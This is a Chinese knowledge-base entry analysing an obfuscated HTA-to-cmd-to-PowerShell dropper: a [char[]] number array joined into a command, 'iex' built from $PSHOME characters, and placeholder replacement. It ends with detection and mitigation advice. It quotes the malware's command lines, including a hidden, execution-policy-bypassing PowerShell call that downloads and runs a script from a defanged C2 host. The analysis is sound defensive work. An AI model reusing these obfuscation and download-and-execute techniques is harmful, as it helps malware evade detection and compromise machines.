---
id: code-analysis-reverse-obfuscation-cmd-powershell-charcode-array-join-pshome-iex-replace
title: cmd 拼字符码数组还原 PowerShell 命令：Set X= -jOIn[CHAr[]](40,39,40,78,…) 写进环境变量、| .($PSHOME[21]+$PSHOME[30]+'x') 用环境变量下标拼出 iex，再用 [char] 拼占位符 -replace 还原引号/管道后 IEX 下载远程脚本
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: cmd-charcode-array-join-pshome-iex-replace
tags:
- code-analysis
- obfuscation
- powershell
- cmd
- charcode
- pshome
- replace
- iex
- downloadstring
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1398
  verified_at: '2026-12-19T22:59:26+08:00'
  notes: 已对照原文核对：[char[]](40,39,40,78,…) -join 写环境变量 AYW、 (( [21]+[30]+'x')) 拼出 iex、[char]72+108+106→Hlj 与 [char]52+106+122→4jz 的 Replace 还原引号/管道、stage1/stage2 的 downloadstring(...)|IEX 均与原文一致；已验算  标准路径下标 21=i、30=e；PoC 为 Python 复写示意。
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-cmd-powershell-charcode-array-join-pshome-iex-replace/
draft: false
kb_aliases:
- '[char[]] 数字数组 -join 还原 PS 命令'
- $PSHOME 下标拼 iex
- '[char] 拼占位符 replace 还原引号'
- 环境变量存 PowerShell 表达式
- cmd charcode array pshome iex
---

## 一句话结论

HTA 解出命令行后交给 `cmd.exe /c`：`Set AYW= -jOIn[CHAr[]] (40,39,40,78,39,43,…)` 把一长串 ASCII 数字用 `-join` 拼成 PowerShell 表达式放进环境变量，再 `| . ( $pshOme[21]+$PSHoMe[30]+'x')`——从 `$PSHOME` 字符串取第 21、30 个字符拼上 `x` 得到 `iex` 来执行它；表达式内部用字符串拼接把 `Hlj`/`4jz` 占位符经 `-replace`（用 `[char]72+[char]108+[char]106` 和 `[char]52+[char]106+[char]122` 拼出）替换成 `'` 和 `|`，最终还原出 `(New-Object Net.Webclient).downloadstring('<C2>/check/index')|IEX` 下载执行二阶段。

## 原理

- **第一层：cmd 里的 [char[]] 数字数组**：文章截获的命令行是 `c:\Windows\System32\Cmd.eXE /c "Set AYW= -jOIn[CHAr[]] (40,39,40,78,39,43,39,101,119,45,...)"` 之后接着 `^| . ( $pshOme[21]+$PSHoMe[30]+'x') && Set gnPq=ECHO inVOKe-ExPRessiON (get-ItEM eNV:AYw).valUe ^| pOWERsHElL -noPRoFI -EXEcuTiOnpOlI BYPASS -noNi -NoeXi -WindoWStYlE HIdDen -& c:\WiNDOws\sYsTEM32\Cmd.eXE /c %gNpq%"`。
  - `[char[]](40,39,40,...)` 把每个整数变成字符：40=`(`、39=`'`、78=`N`、43=`+`、101=`e`、119=`w`、45=`-`…（文件中 `-join[char[]](40,78,...)` 顺序是乱的，读者可随后按 ASCII 逐个还原）。
  - `-join` 把它们拼成一整条 PowerShell 表达式字符串，赋给 cmd 环境变量 `AYW`。
- **第二层：$PSHOME 下标拼 `iex`**：`$PSHOME` 的值为 `C:\Windows\System32\WindowsPowerShell\v1.0`（0 基下标 21 是 `i`、30 是 `e`），`$pshome[21]+$pshome[30]+'x'` → `"iex"`。cmd 里 `| . ( $pshOme[21]+$PSHoMe[30]+'x')` 等于把前一个管道结果（`AYW` 的表达式）作为字符串交给 `iex` 执行——命令里不出现 `iex`/`Invoke-Expression` 字样，直接躲字符串检测。
- **第三层：占位符替换还原引号/管道**：数组拼出的表达式形如
  `('N'+'ew-O'+'bject Net.W'+'ebclient)'+'.'+'downlo'+'adstring(Hlj'+'jht'+'tp:'+'//…'+'*Hlj)'+'4j'+'zIEX').RepLaCe(([chAr]72+[chAr]108+[chAr]106),[StrIng][chAr]39).RepLaCe(([chAr]52+[chAr]106+[chAr]122),'|')`
  - 字符串拼接出的整体是 `('New-Object Net.Webclient).downloadstring(Hljhttp://…Hlj)4jzIEX`（`Hlj` 围住 URL 占 `'`，`4jz` 占 `|`）。
  - `.Replace(([char]72+[char]108+[char]106),[string][char]39)`：`72+108+106` 拼成 `"Hlj"`，`[string][char]39` 是 `'` → 把 `Hlj` 换成单引号；`.Replace(([char]52+[char]106+[char]122),'|')` 把 `"4jz"` 换成 `|` → 变成 `('New-Object Net.Webclient).downloadstring('http://…')|IEX`，即 `(New-Object Net.Webclient).downloadstring('URL') | IEX`。
  - 注意 `-replace` 的 `pattern` 参数也可由 `[char]` 拼出，使命令行里看不到 `Hlj`/`4jz` 的字面值。
- **第三层拼出的下载链**：解混淆后阶段 1 公式为 `(New-Object Net.Webclient).downloadstring('<C2>/check/index')|IEX`（原文脱敏后为 `findupdatems[.]com/check/index`）；IEX 会执行下载回来的脚本（分析时未能取到二阶段）。
- 另：`Set gnPq=ECHO invoke-Expression (Get-Item env:AYW).Value | powershell -noprofile -executionpolicy bypass -noni -noexit -windowstyle hidden` 是另一种把 `AYW` 变量值交给 `.iex` 的写法。

## 触发条件

- 恶意 HTA/VBS 通过 `cmd.exe /c` 拼出 `Set X= ...` 与 `[char[]](...)` 数字数组；命令行中出现 `-join[char[]]` 与 `$PSHOME`/`$pshome` 索引拼接。
- 目标机 PowerShell 的 `$PSHOME` 为标准安装路径（`C:\Windows\System32\WindowsPowerShell\v1.0`），下标的 21/30 才恰好是 `i`/`e`。
- 能执行 `-join`/`[char[]]` 等 PowerShell 表达式（PowerShell 2.0+，Windows 7 默认有）。

## 利用步骤

1. 从 HTA 的 VBScript（字符移位解码后）取得 cmd 命令行；看到 `Set <VAR>= -jOIn[CHAr[]](...)`。
2. 抄出括号里的数字列表，用 `''.join(chr(n) for n in nums)` 还原成 PowerShell 表达式（或直接看它计算出的字符串）。
3. 化简 Replace：`Hlj`→`'`、`4jz`→`|`（或按脚本里的 `[char]` 和直接看是哪个字符），得到真实 PS 语句。
4. 通过把 `| .(...)` 里的 `$pshome[21]+$pshome[30]+'x'` 算一下，确认它就是 `iex`（或在 PowerShell 中 `"$($PSHOME[21])$($PSHOME[30])x"` 看输出）。
5. 取出下载 URL（原文为 `<C2>/check/index`），把 `downloadstring(URL)|IEX` 重写为 `downloadstring(URL)` 并保存脚本；本地读脚本即可了解二阶段（有时可配合 https 沙箱回放）。

## PoC

```python
nums = [40,39,40,78,39,43,39,101,119,45,79,39,43,39,98,106,101,99,116,32,78,101,116,46,87]  # 示例前缀
s = ''.join(chr(n) for n in nums)
print(s)          # -> "( 'N' + 'e' + 'w' ..." 逐步拼出表达式

# 验证 $PSHOME 下标拼 iex（PowerShell 标准路径 C:\Windows\System32\WindowsPowerShell\v1.0）
pshome = r"C:\Windows\System32\WindowsPowerShell\v1.0"
print(pshome[21] + pshome[30] + 'x')   # -> iex
```

（数字数组很长，用 `chr()` 循环是核心；`Replace` 的还原见「原理」。）

## 变体与关联

- 关联：[[code-analysis-reverse-obfuscation-powershell-envsubstr-index-reorder-deflate-reverse]]（用 `$Env:COMSpEc[4,15,25]` 子串拼出 `iex` 的同族——从其他内置字符串的首字符/下标取字）、[[code-analysis-reverse-obfuscation-powershell-string-format-concat-backtick-regex-deobfuscation]]、[[code-analysis-reverse-obfuscation-powershell-integer-array-scriptblock]]、[[code-analysis-reverse-obfuscation-powershell-braced-variable-format-reorder]]。
- 关联：[[code-analysis-reverse-obfuscation-fake-captcha-hta-js-charcode-powershell]]（JS 字符码数组→PowerShell）、[[code-analysis-reverse-obfuscation-hta-vbscript-hyphen-fill-string]]、[[code-analysis-reverse-obfuscation-vbs-chr-junk-powershell-selfread-gzip-reverse-appdomain-load]]。
- 变体：`$PSHOME[21]` 换成 `$env:ComSpec[4]+$env:ComSpec[24]`、`"IeX"` 大小写混淆、`&($ExecutionContext...)`；占位符换成任意 2~4 字符词。
- 变体：不使用 `-join[char[]]` 而用字符串拼接 `'N'+'ew-O'+...`、或者从环境变量/注册表读数字矩阵再 `[char]`。
- 边界：`$PSHOME` 下标对 PowerShell 7 (`C:\Program Files\PowerShell\7`) 不一定成立——目标机不是标准 PowerShell 时下标符号不匹配，可用 `$ExecutionContext` 替代。

## 检测与防御

- 检测：命令行/Process Creation 中出现 `-join[char[]]`、`$PSHOME[`、`[char]72`/`[string][char]39` 这类 `[char]` 组合、`-replace(([char]`；Office/HTA 进程的子进程 `cmd.exe -c` 后跟 `powershell -noprofile -executionpolicy bypass -noni` — 强可疑。
- 检测：`WINWORD`/`mshta` → `cmd.exe` → `powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass` 的父链；PowerShell Script Block Logging / AMSI 能捕获执行时明文，可做检测源。
- 缓解：受限语言模式 / AppLocker 限制 mshta/PowerShell；禁用宏；启用 PowerShell 日志 (4104) 与 AMSI 内容日志；企业网关阻断未知域下载。
